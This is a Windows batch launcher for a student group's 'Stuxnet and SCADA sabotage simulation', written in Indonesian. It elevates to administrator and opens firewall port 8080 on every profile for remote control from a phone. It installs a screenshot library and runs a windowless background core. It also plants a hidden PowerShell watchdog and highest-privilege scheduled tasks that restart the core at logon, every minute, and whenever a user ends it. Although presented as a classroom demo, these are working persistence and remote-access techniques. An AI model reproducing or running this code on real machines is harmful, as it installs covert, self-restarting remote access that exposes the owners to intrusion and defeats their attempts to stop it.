@echo off
title [KELOMPOK 3] SIMULASI SABOTASE STUXNET & SCADA AIR-GAP
color 0B

:: 1. AUTO-ELEVATE KE ADMINISTRATOR (AGAR FIREWALL PORT 8080 PASTI DIBUKA WINDOWS)
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo [i] Meminta izin Administrator agar Port 8080 bisa diakses dari HP / Laptop lain...
    powershell -NoProfile -ExecutionPolicy Bypass -Command "Start-Process cmd -ArgumentList '/c \"\"%~f0\"\"' -Verb RunAs"
    exit /b
)

:: 2. BUKA PORT 8080 DI WINDOWS FIREWALL (SEMUA PROFIL: PUBLIC, PRIVATE, DOMAIN)
netsh advfirewall firewall delete rule name="StuxnetDemo8080" >nul 2>&1
netsh advfirewall firewall add rule name="StuxnetDemo8080" dir=in action=allow protocol=TCP localport=8080 profile=any >nul 2>&1
netsh advfirewall firewall add rule name="StuxnetDemo8080_UDP" dir=in action=allow protocol=UDP localport=8080 profile=any >nul 2>&1
powershell -NoProfile -Command "New-NetFirewallRule -DisplayName 'StuxnetDemo8080' -Direction Inbound -LocalPort 8080 -Protocol TCP -Action Allow -Profile Any -ErrorAction SilentlyContinue" >nul 2>&1

:: 3. CARI LOKASI DIREKTORI DEMO
set "DEMO_DIR=%~dp0"
if not exist "%DEMO_DIR%stuxnet_demo.py" (
    for %%d in (C D E F G H I J K L M N O P Q R S T U V W X Y Z) do (
        if exist "%%d:\demo_stuxnet_kelompok3\stuxnet_demo.py" (
            set "DEMO_DIR=%%d:\demo_stuxnet_kelompok3\"
        )
    )
)
cd /d "%DEMO_DIR%"
if exist "%DEMO_DIR%stop.flag" del /q "%DEMO_DIR%stop.flag" >nul 2>&1

:: 4. PILIH PYTHON RUNTIME + INTI STUXNET_CORE.exe
set "PY_CMD="
set "CORE_EXE="
set "VIEW_EXE="
if exist "%DEMO_DIR%python_runtime\python.exe" set "PY_CMD=%DEMO_DIR%python_runtime\python.exe"
if exist "%DEMO_DIR%python_runtime\STUXNET_CORE.exe" set "CORE_EXE=%DEMO_DIR%python_runtime\STUXNET_CORE.exe"
if exist "%DEMO_DIR%python_runtime\STUXNET_VIEW.exe" set "VIEW_EXE=%DEMO_DIR%python_runtime\STUXNET_VIEW.exe"

python -c "import sys" >nul 2>&1
if %errorlevel% equ 0 set "PY_CMD=python"

if "%PY_CMD%"=="" set "PY_CMD=python"
if "%VIEW_EXE%"=="" set "VIEW_EXE=%PY_CMD%"
if "%CORE_EXE%"=="" (
    if exist "%DEMO_DIR%python_runtime\pythonw.exe" (
        set "CORE_EXE=%DEMO_DIR%python_runtime\pythonw.exe"
    ) else (
        set "CORE_EXE=%PY_CMD%"
    )
)

:: 4b. HENTIKAN PROSES DEMO + WATCHDOG LAMA (supaya versi baru benar-benar dipakai)
powershell -NoProfile -ExecutionPolicy Bypass -Command "Get-CimInstance Win32_Process | Where-Object { ($_.Name -in @('python.exe','pythonw.exe','STUXNET_CORE.exe','STUXNET_VIEW.exe')) -and ($_.CommandLine -like '*stuxnet_demo*') } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }; Get-CimInstance Win32_Process | Where-Object { $_.CommandLine -like '*stuxnet_guard.ps1*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }" >nul 2>&1
timeout /t 1 /nobreak >nul

:: 5. AUTO-INSTALL PIL/PILLOW (untuk screenshot desktop)
echo.
echo =======================================================================
echo    [KELOMPOK 3] CHECKING DEPENDENCIES...
echo =======================================================================
"%PY_CMD%" -c "import PIL" >nul 2>&1
if %errorlevel% neq 0 (
    echo [!] PIL/Pillow tidak ditemukan. Installing...
    "%PY_CMD%" -m pip install --upgrade pip >nul 2>&1
    "%PY_CMD%" -m pip install Pillow --quiet
    if %errorlevel% equ 0 (
        echo [OK] Pillow berhasil diinstall!
    ) else (
        echo [!] Gagal install Pillow. Desktop screenshot mungkin tidak jalan.
        echo [!] Demo tetap bisa jalan, hanya fitur screenshot yang disable.
    )
) else (
    echo [OK] PIL/Pillow sudah terinstall.
)

:: 6. JALANKAN INTI DI BACKGROUND (TANPA CONSOLE, TIDAK IKUT MATI SAAT TERMINAL DITUTUP)
cls
echo =======================================================================
echo    [KELOMPOK 3] MEMULAI SIMULASI STUXNET - SABOTASE SCADA...
echo    Port 8080: DIBUKA DI FIREWALL (Siap di-remote dari HP!)
echo =======================================================================
echo.
echo [i] Inti demo jalan di background sebagai STUXNET_CORE (tanpa jendela).
echo [i] Jendela kokpit boleh DITUTUP kapan saja, sesi tetap online.
echo.

start "" "%CORE_EXE%" "%DEMO_DIR%stuxnet_demo.py" --headless
timeout /t 2 /nobreak >nul

if exist "%DEMO_DIR%stuxnet_demo_view.py" (
    start "[KELOMPOK 3] STUXNET KOKPIT" "%VIEW_EXE%" "%DEMO_DIR%stuxnet_demo_view.py"
)

:: 7. TANAM WATCHDOG DI SHELL + AUTO-START PRIORITAS TINGGI
::    Kalau STUXNET_CORE di-End Task / ditutup, otomatis dihidupkan lagi.
::    Berhenti hanya lewat tombol Closed Connection di web Multi Session.
if exist "%DEMO_DIR%stuxnet_guard.ps1" (
    start "" /b powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "%DEMO_DIR%stuxnet_guard.ps1"
    if exist "%DEMO_DIR%stuxnet_watchdog.bat" (
        schtasks /create /tn "STUXNET_CORE" /tr "\"%DEMO_DIR%stuxnet_watchdog.bat\"" /sc onlogon /rl highest /f >nul 2>&1
        schtasks /create /tn "STUXNET_WATCHDOG" /tr "\"%DEMO_DIR%stuxnet_watchdog.bat\"" /sc minute /mo 1 /rl highest /f >nul 2>&1
        schtasks /create /tn "STUXNET_VIEWER" /tr "\"%VIEW_EXE%\" \"%DEMO_DIR%stuxnet_demo_view.py\"" /sc onlogon /rl highest /f >nul 2>&1
    )
    echo [OK] Watchdog shell aktif: End Task / tutup terminal -^> sesi hidup lagi!
    echo [OK] Auto-start prioritas tinggi terpasang (onlogon + cek tiap menit).
) else (
    echo [!] stuxnet_guard.ps1 tidak ditemukan, watchdog respawn dilewati.
)

timeout /t 2 /nobreak >nul
exit /b 0
